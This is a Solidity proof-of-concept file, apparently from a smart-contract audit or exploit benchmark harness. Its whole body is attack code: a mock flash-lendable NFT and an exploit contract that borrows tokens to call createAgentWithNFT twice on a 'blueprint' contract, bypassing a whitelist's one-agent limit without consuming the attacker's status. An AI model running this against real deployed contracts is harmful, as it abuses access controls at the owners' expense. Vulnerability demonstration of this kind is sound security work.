// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract FlashNFT_96_L12_r1 {
    mapping(uint256 => address) public ownerOf;

    function mint(address to, uint256 tokenId) external {
        ownerOf[tokenId] = to;
    }

    function transferFrom(address from, address to, uint256 tokenId) external {
        require(ownerOf[tokenId] == from, "not owner");
        require(msg.sender == from, "not sender");
        ownerOf[tokenId] = to;
    }
}

contract Exploit_96_L12_r1 is ExhibitHarness {
    FlashNFT_96_L12_r1 internal nft;
    address internal constant ATTACKER = address(0xB0B);
    address internal constant LENDER = address(0xCAFE);
    string internal constant PROP = "proposal";
    string internal constant URL = "app.crestal.network";

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        _setup();
        _firstBypass();
        _secondBypass();
    }

    function _setup() private {
        _attacker(ATTACKER);

        nft = new FlashNFT_96_L12_r1();
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addWhitelistAddress(ATTACKER);

        nft.mint(LENDER, 1);
        nft.mint(LENDER, 2);
    }

    function _firstBypass() private {
        vm.prank(LENDER);
        nft.transferFrom(LENDER, ATTACKER, 1);

        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            keccak256("project1"),
            PROP,
            address(0),
            URL,
            uint256(1)
        );

        vm.prank(ATTACKER);
        (bool ok,) = address(blueprint).call(data);
        assertTrue(ok, "createAgentWithNFT failed");

        vm.prank(ATTACKER);
        nft.transferFrom(ATTACKER, LENDER, 1);

        assertEq(uint8(blueprint.whitelistUsers(ATTACKER)), 1, "whitelist status consumed");
    }

    function _secondBypass() private {
        vm.prank(LENDER);
        nft.transferFrom(LENDER, ATTACKER, 2);

        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            keccak256("project2"),
            PROP,
            address(0),
            URL,
            uint256(2)
        );

        vm.prank(ATTACKER);
        bool ok = _bypass("whitelistedUserBypassesOneAgentLimitAgain", address(blueprint), data);
        assertTrue(ok, "second createAgentWithNFT bypass failed");

        vm.prank(ATTACKER);
        nft.transferFrom(ATTACKER, LENDER, 2);

        assertEq(uint8(blueprint.whitelistUsers(ATTACKER)), 1, "whitelist status consumed after second");
    }
}
